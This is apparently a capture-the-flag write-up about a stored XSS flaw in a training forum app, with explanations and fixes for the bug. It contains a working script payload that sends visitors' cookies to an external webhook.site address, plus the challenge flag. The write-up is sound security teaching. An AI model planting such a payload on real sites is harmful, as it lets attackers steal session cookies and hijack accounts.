
# Stored XSS — Cookie Theft via Forum Comments

- **OWASP:** A03:2021 – Injection (Cross-Site Scripting)
- **CWE:** CWE-79 – Improper Neutralization of Input During Web Page Generation
- **Flag:** `FLAG{xss_st0r3d_1s_n0t_4_f34tur3_w1l}`
- **Authentication:** Required (any logged-in student account)

## The Bug

The Darkly forum allows logged-in users to post comments. These comments are saved and displayed to everyone who visits the thread.

The website does not encode HTML in comments. Therefore, a `<script>` tag is executed by the browser instead of being displayed as text.

This is called **Stored XSS** because the malicious code is saved and runs whenever someone opens the thread.

## How I Found It

1. I posted a simple PoC in a forum comment:

   ```html
   <script>alert("HELLO WORLD")</script>
   ```

   ![PoC payload typed into the comment box](Resources/test.png)

2. The browser displayed the alert, confirming that JavaScript from stored comments was being executed.

   ![Stored payload executes — alert fires from localhost:4942](Resources/result_test.png)

3. To demonstrate the impact, I posted a payload that sends the visitor's accessible cookies to webhook.site:

   ```html
   <script>fetch('https://webhook.site/4b097642-dd96-4f52-9ed5-e71231fdbeff?c='+encodeURIComponent(document.cookie))</script>
   ```

   ![Cookie-stealing payload stored as a comment](Resources/webhook.png)

4. When the automated privileged viewer opened the thread, the script executed and sent the cookies to the webhook.

   ![Webhook receives the victim's session cookie and flag](Resources/webhook_flag.png)

   The captured cookies included the victim's session JWT and the challenge flag. The flag was accessible because its cookie was not protected by `HttpOnly` (See breach 07)

## Exploit

The `exploit.sh` script:

1. Logs in using a student account.
2. Posts the malicious comment.
3. Waits for the privileged viewer to open the thread.
4. Checks the webhook for the captured flag.

JavaScript execution and cookie collection happen in the victim's browser.

## Why It's Dangerous

- **Session hijacking:** Attackers can steal accessible session cookies and impersonate users.
- **Persistence:** The malicious code runs whenever someone visits the thread.
- **Account actions:** JavaScript can perform actions using the victim's authenticated session.

## Fix

- Encode comments before displaying them.
- Use `textContent` instead of inserting untrusted content as HTML.
- Apply a Content Security Policy (CSP).
- Protect sensitive cookies with the `HttpOnly` flag.
- Sanitize user-submitted HTML when necessary.
